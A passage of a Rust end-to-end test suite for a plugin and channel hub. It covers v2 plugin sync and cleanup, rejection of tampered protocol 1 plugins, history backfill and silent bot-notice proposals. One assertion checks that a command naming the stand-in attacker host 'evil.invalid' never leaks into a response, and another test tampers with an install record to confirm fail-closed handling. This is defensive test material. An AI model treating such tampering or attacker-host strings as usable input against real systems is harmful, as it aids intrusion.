    // 3. Wait for real `ExtWsHook` -> `v2_session` to register driver, bind enterprise org,
    //    sync bounded `directory.self_context`, and subscribe.
    eventually_sync("ExtWsHook registers v2plug driver and subscribes", || {
        e.channels.drivers().get(&conn_id).is_some()
            && fake.subscriber_count() > 0
            && fake.directory_self_context_calls() >= 1
    })
    .await;

    let v2_state = e
        .store
        .read(|r| steve_store::connections::v2::load_state(r, &e.ws, &conn_id))
        .expect("load v2 state")
        .expect("v2 state row");
    assert_eq!(v2_state.account_mode, Some(AccountMode::Bot));
    assert_eq!(
        v2_state.tenant_kind,
        Some(steve_channel_api::TenantKind::Enterprise)
    );
    let org_id = v2_state
        .org_party_id
        .expect("enterprise v2 plugin must bind org_party_id");
    let domains = e
        .store
        .read(|r| r.contacts().domains(&e.ws, &org_id))
        .expect("read org domains");
    assert!(
        domains.iter().any(|d| d == "example.com"),
        "expected example.com on enterprise org: {domains:?}"
    );

    // 4. Push SpaceUpdated (with proxied avatar_asset_id) + MessageCreated over live UDS subscription
    //    and fetch the avatar via real HTTP `GET /api/spaces/{id}/avatar` backed by UDS `SMV2`!
    let group_ext = RemoteSpaceId::new("oc_v2_plug_group");
    let group_meta = SpaceMetadata {
        space_id: group_ext.clone(),
        kind: SpaceKind::Group,
        name: "V2 Plugin Group".to_owned(),
        topic: None,
        avatar_url: Some("https://untrusted.invalid/ignored.png".to_owned()),
        avatar_asset_id: Some(AssetId::from("a.c.oc_v2_plug_group.png1")),
        member_count: Some(2),
        human_member_count: Some(1),
        bot_member_count: Some(1),
        external_boundary: ExternalBoundary::InternalOnly,
        shared_space_key: None,
        archived: false,
        native_url: None,
    };
    fake.upsert_space(group_meta.clone(), Vec::new(), true);
    fake.inject_event(InboundEvent::SpaceUpdated(SpaceUpdatedEvent {
        space_id: group_ext.clone(),
        change: SpaceChangeKind::Joined,
        metadata: Some(group_meta),
    }));
    fake.inject_message(
        group_ext.clone(),
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("hello from real store v2 plugin"),
        None,
        None,
    );

    let mut space_id = String::new();
    eventually_sync("space and inbound message persisted from v2plug", || {
        let rows = e
            .store
            .read(|r| steve_store::channel_spaces::rows::list(r, &e.ws, Some(&conn_id), None))
            .unwrap_or_default();
        if let Some(sp) = rows.iter().find(|s| s.external_id == "oc_v2_plug_group") {
            space_id = sp.id.clone();
            let msgs =
                steve_store::testkit::channels::inbound_history(&e.store).unwrap_or_default();
            return msgs
                .iter()
                .any(|m| m.text.as_deref() == Some("hello from real store v2 plugin"));
        }
        false
    })
    .await;

    let avatar_resp = e
        .http
        .get(format!("{}/api/spaces/{space_id}/avatar", e.base))
        .header("cookie", &e.cookie)
        .send()
        .await
        .expect("GET /api/spaces/{id}/avatar");
    assert_eq!(avatar_resp.status().as_u16(), 200);
    assert_eq!(
        avatar_resp
            .headers()
            .get("content-type")
            .and_then(|v| v.to_str().ok()),
        Some("image/png")
    );
    let got_bytes = avatar_resp.bytes().await.expect("avatar bytes");
    assert_eq!(got_bytes.as_ref(), png_bytes.as_slice());

    // 5. Verify boundary metrics recorded for `v2plug` + `directory_sync_total`.
    let prom = steve_hub::metrics::render().expect("Prometheus metrics");
    assert!(
        prom.contains("steve_plugin_calls_total") && prom.contains("v2plug"),
        "missing UDS plugin wire metrics for v2plug"
    );
    assert!(
        prom.contains("steve_channel_v2_directory_sync_total"),
        "missing steve_channel_v2_directory_sync_total metric"
    );

    // 6. Disconnect with `?revoke_upstream=true`: invokes v2 `session.disconnect`, stops plugin,
    //    removes instance dir, and unlinks the Unix socket cleanly!
    let (s, del) = e
        .call(
            "DELETE",
            &format!("/api/connections/{conn_id}?revoke_upstream=true"),
            None,
        )
        .await;
    assert!(s < 300, "{s} {del}");
    assert_eq!(del["upstream_revoke"]["status"], json!("revoked"), "{del}");
    assert!(
        !del.to_string().contains("evil.invalid"),
        "wire manual_command must never leak into disconnect response: {del}"
    );
    eventually_sync(
        "plugin instance dir and UDS socket cleaned on disconnect",
        || !inst_dir.exists() && !std::path::Path::new(&sock_path).exists(),
    )
    .await;
    eprintln!(
        "[e2e] Scenario 5 PASS: Store v2 install -> STEVE_PLUGIN_SOCK UDS -> ExtWsHook -> org/directory sync -> inbound + SMV2 avatar -> revoke & cleanup"
    );
}

/// Scenario 6 (Runtime B10): Fail-closed `protocol: 1` rejection across `rollback`, `connect`, and
/// startup/periodic `reconcile` so legacy provider plugins can never be resurrected from disk.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn scenario6_b10_plugins_reject_unsupported_protocol_on_connect_rollback_and_reconcile() {
    use sha2::Digest;

    let e = IsolatedHubEnv::start().await;
    assert_eq!(e.call("POST", "/api/vault/init", None).await.0, 200);

    let (s, plugins_view) = e.call("GET", "/api/plugins", None).await;
    assert_eq!(s, 200, "{plugins_view}");
    let target = plugins_view["target"]
        .as_str()
        .expect("build target")
        .to_owned();

    let lib = e._home.path().join("v2gate");
    std::fs::create_dir_all(&lib).expect("create v2gate");
    let script = br#"#!/bin/sh
printf '%s' "$STEVE_PLUGIN_SOCK" > sock.txt
exec cat >/dev/null
"#;
    let mut tar = tar::Builder::new(flate2::write::GzEncoder::new(
        Vec::new(),
        flate2::Compression::fast(),
    ));
    let mut header = tar::Header::new_gnu();
    header.set_size(script.len() as u64);
    header.set_mode(0o755);
    header.set_cksum();
    tar.append_data(&mut header, "bin/v2gate", &script[..])
        .expect("tar v2gate");
    let archive = tar.into_inner().expect("tar finish").finish().expect("gz");
    std::fs::write(lib.join("v2gate.tar.gz"), &archive).expect("write archive");
    let sha = hex::encode(sha2::Sha256::digest(&archive));
    let mut artifacts = serde_json::Map::new();
    artifacts.insert(target, json!({"url": "v2gate.tar.gz", "sha256": sha}));

    // Publish 0.1.0 first, install it, then publish 0.2.0 and upgrade so `installed.json` has
    // both `current` (0.2.0) and locally cached `previous` (0.1.0).
    let make_index = |latest: &str, versions: Value| {
        json!({
            "store": 2,
            "name": "Protocol Gate Store",
            "plugins": [{
                "id": "v2gate",
                "kind": "provider",
                "platform": "example",
                "platform_name": {"en": "Example", "zh-CN": "示例"},
                "identities": ["bot"],
                "name": "V2 Gate",
                "summary": "Protocol gate test plugin",
                "capabilities": [{"id": "im.receive", "risk": "read"}],
                "latest": latest,
                "versions": versions,
            }]
        })
    };
    let ver_entry = |v: &str| {
        json!({
            "version": v,
            "protocol": 2,
            "entry": "bin/v2gate",
            "config": [],
            "artifacts": artifacts.clone(),
        })
    };
    std::fs::write(
        lib.join("steve-store.json"),
        make_index("0.1.0", json!([ver_entry("0.1.0")])).to_string(),
    )
    .expect("write 0.1.0 index");

    let (s, added) = e
        .call("POST", "/api/plugins/stores", Some(json!({"address": lib})))
        .await;
    assert_eq!(s, 200, "{added}");
    let store_id = added["id"].as_str().expect("store id").to_owned();

    let (s, inst1) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2gate"),
            None,
        )
        .await;
    assert_eq!(s, 200, "{inst1}");

    std::fs::write(
        lib.join("steve-store.json"),
        make_index("0.2.0", json!([ver_entry("0.2.0"), ver_entry("0.1.0")])).to_string(),
    )
    .expect("write 0.2.0 index");
    let (s, refreshed) = e
        .call(
            "POST",
            &format!("/api/plugins/stores/{store_id}/refresh"),
            None,
        )
        .await;
    assert_eq!(s, 200, "{refreshed}");
    let (s, inst2) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2gate"),
            None,
        )
        .await;
    assert_eq!(s, 200, "{inst2}");

    let installed_json_path = e._home.path().join(format!(
        "steve/plugins/installed/{store_id}/v2gate/installed.json"
    ));

    // 1. Tamper cached `previous` version to legacy `protocol: 1` -> HTTP `rollback` MUST refuse!
    let mut rec: Value = serde_json::from_str(
        &std::fs::read_to_string(&installed_json_path).expect("read installed.json"),
    )
    .expect("parse installed.json");
    assert_eq!(rec["current"]["version"]["version"], "0.2.0");
    assert_eq!(rec["previous"]["version"]["version"], "0.1.0");
    rec["previous"]["version"]["protocol"] = json!(1);
    std::fs::write(
        &installed_json_path,
        serde_json::to_vec_pretty(&rec).unwrap(),
    )
    .expect("write tampered previous protocol=1");

    let (st_rb, rb_body) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2gate/rollback"),
            Some(json!({})),
        )
        .await;
    assert!(
        (400..500).contains(&st_rb),
        "cached rollback to protocol: 1 must be refused with 4xx, got {st_rb}: {rb_body}"
    );
    let rec_after_rb: Value = serde_json::from_str(
        &std::fs::read_to_string(&installed_json_path).expect("re-read installed.json"),
    )
    .expect("parse after rollback");
    assert_eq!(
        rec_after_rb["current"]["version"]["version"], "0.2.0",
        "refused rollback must preserve 0.2.0 as current"
    );

    // 2. Tamper `current` version to legacy `protocol: 1` -> HTTP `connect` MUST refuse!
    rec["current"]["version"]["protocol"] = json!(1);
    std::fs::write(
        &installed_json_path,
        serde_json::to_vec_pretty(&rec).unwrap(),
    )
    .expect("write tampered current protocol=1");

    let (st_conn, conn_body) = e
        .call(
            "POST",
            &format!("/api/plugins/installed/{store_id}/v2gate/connect"),
            Some(json!({"config": {}})),
        )
        .await;
    assert!(
        (400..500).contains(&st_conn),
        "connect on protocol: 1 provider must be refused with 4xx, got {st_conn}: {conn_body}"
    );

    // 3. Seed a pre-existing on-disk instance referencing this `protocol: 1` plugin and invoke
    //    `Plugins::reconcile`: reconcile MUST skip starting it (never spawns or writes sock.txt).
    let inst_id = "inst_legacy_proto1";
    let inst_dir = e
        ._home
        .path()
        .join(format!("steve/plugins/instances/{inst_id}"));
    let inst_data = inst_dir.join("data");
    std::fs::create_dir_all(&inst_data).expect("create instance data dir");
    let sock_file = e
        ._home
        .path()
        .join("steve/run/p-legacyproto1.sock")
        .display()
        .to_string();
    let inst_rec = json!({
        "id": inst_id,
        "store": store_id,
        "plugin": "v2gate",
        "ws": e.ws,
        "me": e.owner_user_id,
        "socket": sock_file,
        "config": {},
        "secret_item": "sec_unused_proto1",
        "connection": e.bot_conn_id,
        "created": 1
    });
    std::fs::write(
        inst_dir.join("instance.json"),
        serde_json::to_vec_pretty(&inst_rec).unwrap(),
    )
    .expect("write legacy instance.json");

    e.domain.plugins.reconcile(&e.modules).await;
    assert!(
        matches!(e.domain.plugins.status(inst_id), PluginStatus::Stopped),
        "reconcile must NEVER launch a protocol: 1 provider instance"
    );
    assert!(
        !inst_data.join("sock.txt").exists(),
        "protocol: 1 plugin binary must never execute during reconcile"
    );
    eprintln!(
        "[e2e] Scenario 6 PASS: B10 protocol: 1 fail-closed rejection verified on rollback, connect, and reconcile"
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn scenario_7_on_demand_history_sync_over_http_record_and_manual_backfill() {
    let e = IsolatedHubEnv::start().await;
    let now = TimestampMs::now_utc().as_i64();

    // 1. Empty/stale space opens GET /api/conversations/{space}/record -> triggers UDS list_history.
    let stale_ext = "oc_e2e_on_demand_stale";
    e.bot_fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::from(stale_ext),
            kind: SpaceKind::Group,
            name: "On-Demand Wired Group".to_owned(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(4),
            human_member_count: Some(3),
            bot_member_count: Some(1),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        Vec::new(),
        true,
    );
    let stale_space = e.seed_space(
        &e.bot_conn_id,
        stale_ext,
        "On-Demand Wired Group",
        None,
        now,
    );
    e.bot_fake.inject_message(
        stale_ext,
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("missed msg on remote"),
        None,
        None,
    );
    // Sleep slightly so wall-clock ch.now() > msg.created_at for half-open [from, to) filtering.
    tokio::time::sleep(Duration::from_millis(15)).await;
    assert_eq!(e.bot_fake.history_call_count(), 0);

    let rec_path = format!("/api/conversations/{}/record", conv_space(&stale_space));
    let (st, rec) = e.call("GET", &rec_path, None).await;
    assert_eq!(st, 200, "GET {rec_path} failed: {rec}");
    let rows = rec["records"].as_array().expect("records array");
    assert_eq!(rows.len(), 1, "{rec}");
    assert_eq!(rows[0]["text"], "missed msg on remote");
    assert_eq!(e.bot_fake.history_call_count(), 1);

    // 2. Immediate reload hits cooldown (0 extra list_history RPCs).
    let (st2, _) = e.call("GET", &rec_path, None).await;
    assert_eq!(st2, 200);
    assert_eq!(e.bot_fake.history_call_count(), 1);

    // 3. Paging backward (`before`+`before_id`) must NOT trigger on-demand sync even after invalidate
    // and clearing the durable per-space reconciliation marker.
    e.channels.history_sync().invalidate(&e.ws, &stale_space);
    e.channels
        .store()
        .write(|w| {
            steve_store::channel_positions::clear_space_reconciled_at(
                w,
                &e.bot_conn_id,
                &stale_space,
            )
        })
        .unwrap();
    let first_id = rows[0]["id"].as_str().unwrap();
    let first_created = rows[0]["created"].as_i64().unwrap();
    let (st_page, _) = e
        .call(
            "GET",
            &format!("{rec_path}?before={first_created}&before_id={first_id}"),
            None,
        )
        .await;
    assert_eq!(st_page, 200);
    assert_eq!(e.bot_fake.history_call_count(), 1);

    // 4. Owner-only POST /api/channels/connections/{id}/backfill recovers targeted space + sets cooldown.
    let manual_ext = "oc_e2e_manual_bf";
    e.bot_fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::from(manual_ext),
            kind: SpaceKind::Group,
            name: "Manual Backfill Wired Group".to_owned(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(4),
            human_member_count: Some(3),
            bot_member_count: Some(1),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        Vec::new(),
        true,
    );
    let manual_space = e.seed_space(
        &e.bot_conn_id,
        manual_ext,
        "Manual Backfill Wired Group",
        None,
        now,
    );
    e.bot_fake.inject_message(
        manual_ext,
        PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
        ActorOrigin::Peer,
        MessageContent::plain("missed manual backfill msg"),
        None,
        None,
    );
    tokio::time::sleep(Duration::from_millis(15)).await;
    let bf_to = TimestampMs::now_utc().as_i64();
    let (st_bf, bf_body) = e
        .call(
            "POST",
            &format!("/api/channels/connections/{}/backfill", e.bot_conn_id),
            Some(json!({
                "space_ids": [&manual_space],
                "from_ms": now - 60_000,
                "to_ms": bf_to,
            })),
        )
        .await;
    assert_eq!(st_bf, 200, "POST manual backfill failed: {bf_body}");
    assert_eq!(bf_body["succeeded_spaces"], 1);
    assert_eq!(bf_body["recovered"], 1);
    assert_eq!(e.bot_fake.history_call_count(), 2);

    let (st_mrec, mrec) = e
        .call(
            "GET",
            &format!("/api/conversations/{}/record", conv_space(&manual_space)),
            None,
        )
        .await;
    assert_eq!(st_mrec, 200, "{mrec}");
    assert_eq!(mrec["records"][0]["text"], "missed manual backfill msg");
    assert_eq!(
        e.bot_fake.history_call_count(),
        2,
        "manual backfill recent window must put space in on-demand cooldown"
    );
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn scenario_g0_bot_notice_and_propose_silent_through_lifecycle() {
    use steve_channel_api::{
        CardAction, CardHeader, CardTone, MemberRole, SemanticCard, SpaceMember,
    };
    use steve_channels::outbound::{OutLink, Outbox};
    use steve_channels::respond::{Plan, Responder};
    use steve_channels::rules::Act;
    use steve_channels::{Replies, spaces};
    use steve_store::testkit::channels::inspect;

    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();
    let dm_remote = "dm_bot_alarm_e2e";

    let bot_sender = PrincipalRef::bot("bot_alarm_1", "AlarmBot");
    let owner_member = PrincipalRef::human(DEFAULT_OWNER_ID, "Owner");
    e.delegated_fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::from(dm_remote),
            kind: SpaceKind::Direct,
            name: "AlarmBot".to_owned(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(2),
            human_member_count: Some(1),
            bot_member_count: Some(1),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        vec![
            SpaceMember {
                principal: owner_member,
                role: MemberRole::Member,
                joined_at: None,
            },
            SpaceMember {
                principal: bot_sender.clone(),
                role: MemberRole::Bot,
                joined_at: None,
            },
        ],
        true,
    );

    let dm_space_id = e
        .store
        .write(|w| {
            channel_spaces::registration::create(
                w,
                &channel_spaces::registration::Space {
                    ws: &e.ws,
                    system: FakeChannel::SYSTEM,
                    connection: &e.delegated_conn_id,
                    kind: "dm",
                    external: dm_remote,
                    name: "AlarmBot",
                    member_count: 2,
                    bot_count: Some(1),
                    membership_verified_conn: Some(&e.delegated_conn_id),
                    has_external: false,
                    disclosure: "private",
                    participation_mode: steve_types::ParticipationMode::Active,
                    platform: Some("example"),
                    now,
                },
            )?;
            let sid = channel_spaces::rows::by_chat(w, &e.ws, dm_remote)?
                .into_iter()
                .find(|s| s.connection_id == e.delegated_conn_id)
                .expect("seeded delegated DM space")
                .id;
            Ok::<_, StoreError>(sid)
        })
        .expect("create delegated bot DM space");

    let bound = e
        .channels
        .drivers()
        .get(&e.delegated_conn_id)
        .expect("delegated wire driver");

    let make_alert_card = |summary: &str, url: &str| {
        MessageContent::from_blocks(
            vec![ContentBlock::Card {
                card: SemanticCard {
                    header: Some(CardHeader {
                        title: "Severity Alert".to_owned(),
                        subtitle: None,
                        tone: CardTone::Warn,
                    }),
                    body: vec![ContentBlock::Paragraph {
                        inlines: vec![InlineNode::text(summary)],
                    }],
                    fields: vec![],
                    actions: vec![CardAction::Link {
                        label: "Handle Alert".to_owned(),
                        url: url.to_owned(),
                    }],
                    footer: None,
                },
            }],
            Default::default(),
        )
    };

    // 1. G0 bot DM card -> itemless `item_proposal` -> owner clicks `dismiss`: ZERO items created,
    //    zero messages & zero reactions throughout its entire lifecycle.
    let alert_content_1 = make_alert_card(
        "Service error rate threshold exceeded",
        "https://example.invalid/alerts/101",
    );
    let bot_loc_1 = e.delegated_fake.inject_message(
        dm_remote,
        bot_sender.clone(),
        ActorOrigin::Peer,
        alert_content_1.clone(),
        None,
        None,
    );
    let cm_bot_1 = match inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_g0_bot_card_1"),
            cursor: None,
            occurred_at: TimestampMs::new(now),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now),
            payload: InboundEvent::MessageCreated(steve_channel_api::MessageCreatedEvent {
                locator: bot_loc_1.clone(),
                thread_id: None,
                root_locator: None,
                reply_to: None,
                sender: bot_sender.clone(),
                actor_origin: ActorOrigin::Peer,
                content: alert_content_1,
                created_at: TimestampMs::new(now),
                edited_at: None,
                mentions_self: false,
                is_backfill: false,
                deleted: None,
                reactions: Vec::new(),
            }),
        },
    )
    .await
    .expect("ingest G0 bot card 1")
    {
        InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
        other => panic!("expected StoredMessage, got {other:?}"),
    };

    let sig_1 =
        inspect::signals::signal_outcome_work_item_id(&e.store, &cm_bot_1).expect("read signal 1");
    assert!(
        sig_1[1].is_null(),
        "G0 bot notice must NOT pre-create an item: {sig_1:?}"
    );
    assert!(e.store.items().all(&e.ws).unwrap().is_empty());
    let dec_1 = e
        .store
        .decisions()
        .open(&e.ws)
        .unwrap()
        .into_iter()
        .find(|d| d.subject_type == steve_types::ITEM_PROPOSAL_SUBJECT_TYPE)
        .expect("open item_proposal decision 1");
    assert_eq!(dec_1.kind, "propose");
    assert!(dec_1.item_id.is_none());
    assert!(e.delegated_fake.sent_messages().is_empty());
    assert!(
        e.delegated_fake
            .stored_message(&bot_loc_1)
            .expect("stored bot msg 1")
            .reactions
            .is_empty()
    );
    assert_eq!(
        inspect::messages::count_chan_messages_by_outgoing_and_space(&e.store, &dm_space_id)
            .expect("outgoing count 1"),
        0
    );

    // Owner answers proposal `"dismiss"` -> zero items created, proposal marked dismissed, chat silent.
    let (st_no, body_no) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", dec_1.id),
            Some(json!({"choice": steve_types::ITEM_PROPOSAL_CHOICE_DISMISS})),
        )
        .await;
    assert_eq!(st_no, 200, "POST /api/decisions dismiss failed: {body_no}");
    tokio::time::sleep(Duration::from_millis(80)).await;

    assert!(
        e.store.items().all(&e.ws).unwrap().is_empty(),
        "dismissed bot notice proposal must create zero items"
    );
    let prp_1 = e
        .store
        .read(|r| steve_store::item_proposal_repo::by_decision(r, &e.ws, &dec_1.id))
        .unwrap()
        .expect("proposal row 1");
    assert_eq!(prp_1.status, steve_store::ProposalStatus::Dismissed);
    assert!(
        e.delegated_fake.sent_messages().is_empty(),
        "dismissing G0 bot notice proposal must send zero messages"
    );
    assert!(
        e.delegated_fake
            .stored_message(&bot_loc_1)
            .expect("stored bot msg 1 after dismiss")
            .reactions
            .is_empty()
    );
    assert_eq!(
        inspect::messages::count_chan_messages_by_outgoing_and_space(&e.store, &dm_space_id)
            .expect("outgoing count 1 after cancel"),
        0
    );

    // 2. Second G0 bot DM card -> itemless proposal -> approved `"create"` -> completed: silent for whole life!
    let alert_content_2 = make_alert_card(
        "Database replica lag warning",
        "https://example.invalid/alerts/102",
    );
    let bot_loc_2 = e.delegated_fake.inject_message(
        dm_remote,
        bot_sender.clone(),
        ActorOrigin::Peer,
        alert_content_2.clone(),
        None,
        None,
    );
    let cm_bot_2 = match inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_g0_bot_card_2"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 10_000),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 10_000),
            payload: InboundEvent::MessageCreated(steve_channel_api::MessageCreatedEvent {
                locator: bot_loc_2.clone(),
                thread_id: None,
                root_locator: None,
                reply_to: None,
                sender: bot_sender,
                actor_origin: ActorOrigin::Peer,
                content: alert_content_2,
                created_at: TimestampMs::new(now + 10_000),
                edited_at: None,
                mentions_self: false,
                is_backfill: false,
                deleted: None,
                reactions: Vec::new(),
            }),
        },
    )
    .await
    .expect("ingest G0 bot card 2")
    {
        InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
        other => panic!("expected StoredMessage, got {other:?}"),
    };

    let sig_2 =
        inspect::signals::signal_outcome_work_item_id(&e.store, &cm_bot_2).expect("read signal 2");
    assert!(sig_2[1].is_null(), "bot card 2 must not pre-create item");
    assert!(e.store.items().all(&e.ws).unwrap().is_empty());
    let dec_2 = e
        .store
        .decisions()
        .open(&e.ws)
        .unwrap()
        .into_iter()
        .find(|d| d.subject_type == steve_types::ITEM_PROPOSAL_SUBJECT_TYPE)
        .expect("open item_proposal decision 2");

    let (st_yes, body_yes) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", dec_2.id),
            Some(json!({"choice": steve_types::ITEM_PROPOSAL_CHOICE_CREATE})),
        )
        .await;
    assert_eq!(st_yes, 200, "POST /api/decisions create failed: {body_yes}");
    tokio::time::sleep(Duration::from_millis(80)).await;
    let prp_2 = e
        .store
        .read(|r| steve_store::item_proposal_repo::by_decision(r, &e.ws, &dec_2.id))
        .unwrap()
        .expect("proposal row 2");
    assert_eq!(prp_2.status, steve_store::ProposalStatus::Created);
    let item_2 = prp_2.item_id.expect("materialized item 2");
    assert!(
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &item_2))
            .expect("check binding 2 after approve")
            .is_none(),
        "approved proposed item must remain unbound"
    );

    e.finish_item_via_http(&item_2, "Alert remediated silently.")
        .await;
    tokio::time::sleep(Duration::from_millis(80)).await;

    let item_2_closed = e
        .store
        .items()
        .get(&item_2)
        .expect("get closed item 2")
        .unwrap();
    let outbox_check = Outbox::new(OutLink::new())
        .on_item_finished(&e.channels, &item_2_closed)
        .await
        .expect("on_item_finished check");
    assert_eq!(
        outbox_check, None,
        "G0 bot-notice item must produce no Done message or draft on completion"
    );
    assert!(
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &item_2))
            .expect("check binding 2 after finish")
            .is_none()
    );
    assert!(e.delegated_fake.sent_messages().is_empty());
    assert!(
        e.delegated_fake
            .stored_message(&bot_loc_2)
            .expect("stored bot msg 2")
            .reactions
            .is_empty()
    );
    assert_eq!(
        inspect::messages::count_chan_messages_by_outgoing_and_space(&e.store, &dm_space_id)
            .expect("outgoing count 2"),
        0
    );

    // 3. Human `create_item` rule + `to_item` (`acknowledge = false`) on DelegatedUser:
    //    itemless `tier_decide = true` proposal, zero thread bindings, zero sent messages, and zero Ack reactions.
    let human_group_remote = "group_human_propose_e2e";
    let human_peer = PrincipalRef::human(DEFAULT_PEER_ID, "Ada");
    e.delegated_fake.upsert_space(
        SpaceMetadata {
            space_id: RemoteSpaceId::from(human_group_remote),
            kind: SpaceKind::Group,
            name: "Human Propose Ops".to_owned(),
            topic: None,
            avatar_url: None,
            avatar_asset_id: None,
            member_count: Some(2),
            human_member_count: Some(2),
            bot_member_count: Some(0),
            external_boundary: ExternalBoundary::InternalOnly,
            shared_space_key: None,
            archived: false,
            native_url: None,
        },
        vec![],
        true,
    );
    let human_group_id = e.seed_space(
        &e.delegated_conn_id,
        human_group_remote,
        "Human Propose Ops",
        Some(true),
        now,
    );
    let propose_rules = json!([{"when": {"kind": "all"}, "act": "create_item"}]);
    let empty_defaults = json!({});
    e.store
        .write(|w| {
            space_prefs::configure(
                w,
                &human_group_id,
                &space_prefs::Settings {
                    duty: "",
                    rules: Some(&propose_rules),
                    participation_mode: steve_types::ParticipationMode::Active,
                    item_intake: None,
                    item_intake_set_by: None,
                    collab: false,
                    memory_scope: "space",
                    disclosure: "internal",
                    item_defaults: &empty_defaults,
                    revision: 1,
                },
                now + 20_000,
            )
        })
        .expect("configure create_item rule");

    let human_propose_loc = e.delegated_fake.inject_message(
        human_group_remote,
        human_peer.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("可以评估下下周加一个告警聚合视图"),
        None,
        None,
    );
    let cm_human_propose = match inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_human_propose_1"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 21_000),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 21_000),
            payload: InboundEvent::MessageCreated(steve_channel_api::MessageCreatedEvent {
                locator: human_propose_loc.clone(),
                thread_id: None,
                root_locator: None,
                reply_to: None,
                sender: human_peer.clone(),
                actor_origin: ActorOrigin::Peer,
                content: MessageContent::plain("可以评估下下周加一个告警聚合视图"),
                created_at: TimestampMs::new(now + 21_000),
                edited_at: None,
                mentions_self: true,
                is_backfill: false,
                deleted: None,
                reactions: Vec::new(),
            }),
        },
    )
    .await
    .expect("ingest human propose msg")
    {
        InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
        other => panic!("expected StoredMessage, got {other:?}"),
    };

    let sig_hp = inspect::signals::signal_outcome_work_item_id(&e.store, &cm_human_propose)
        .expect("read human propose signal");
    assert!(
        sig_hp[1].is_null(),
        "human propose rule must open itemless proposal before creating item: {sig_hp:?}"
    );
    let dec_hp = e
        .store
        .decisions()
        .open(&e.ws)
        .unwrap()
        .into_iter()
        .find(|d| d.subject_type == steve_types::ITEM_PROPOSAL_SUBJECT_TYPE)
        .expect("open human rule item_proposal decision");
    let hp_prompt = dec_hp
        .question_template
        .as_ref()
        .and_then(steve_types::DecisionPrompt::item_proposal)
        .expect("human rule ItemProposal prompt");
    assert!(
        hp_prompt.tier_decide,
        "human channel rule must surface in primary tier"
    );
    assert!(e.delegated_fake.sent_messages().is_empty());
    assert!(
        e.delegated_fake
            .stored_message(&human_propose_loc)
            .expect("stored human propose msg")
            .reactions
            .is_empty(),
        "propose rule must NOT place an Ack reaction"
    );
    assert_eq!(
        inspect::messages::count_chan_messages_by_outgoing_and_space(&e.store, &human_group_id)
            .expect("human propose outgoing count"),
        0
    );
    let (st_hp, body_hp) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", dec_hp.id),
            Some(json!({"choice": steve_types::ITEM_PROPOSAL_CHOICE_CREATE})),
        )
        .await;
    assert_eq!(st_hp, 200, "accept human rule proposal failed: {body_hp}");
    tokio::time::sleep(Duration::from_millis(80)).await;
    let prp_hp = e
        .store
        .read(|r| steve_store::item_proposal_repo::by_decision(r, &e.ws, &dec_hp.id))
        .unwrap()
        .expect("human proposal row");
    let item_hp = prp_hp.item_id.expect("materialized human rule item");
    assert!(
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &item_hp))
            .expect("check human propose binding")
            .is_none(),
        "human item proposal must NOT bind channel task"
    );

    // Explicitly verify `Replies::to_item` (`acknowledge = false`) does NOT bind or react.
    let human_to_item_loc = e.delegated_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        human_peer.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("顺手把这条转成事项"),
        None,
        None,
    );
    let record_space_id = e.seed_space(
        &e.delegated_conn_id,
        DEFAULT_GROUP_SPACE,
        "Human Record Space",
        Some(true),
        now + 30_000,
    );
    let cm_to_item = match inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_human_to_item"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 31_000),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 31_000),
            payload: InboundEvent::MessageCreated(steve_channel_api::MessageCreatedEvent {
                locator: human_to_item_loc.clone(),
                thread_id: None,
                root_locator: None,
                reply_to: None,
                sender: human_peer,
                actor_origin: ActorOrigin::Peer,
                content: MessageContent::plain("顺手把这条转成事项"),
                created_at: TimestampMs::new(now + 31_000),
                edited_at: None,
                mentions_self: false,
                is_backfill: false,
                deleted: None,
                reactions: Vec::new(),
            }),
        },
    )
    .await
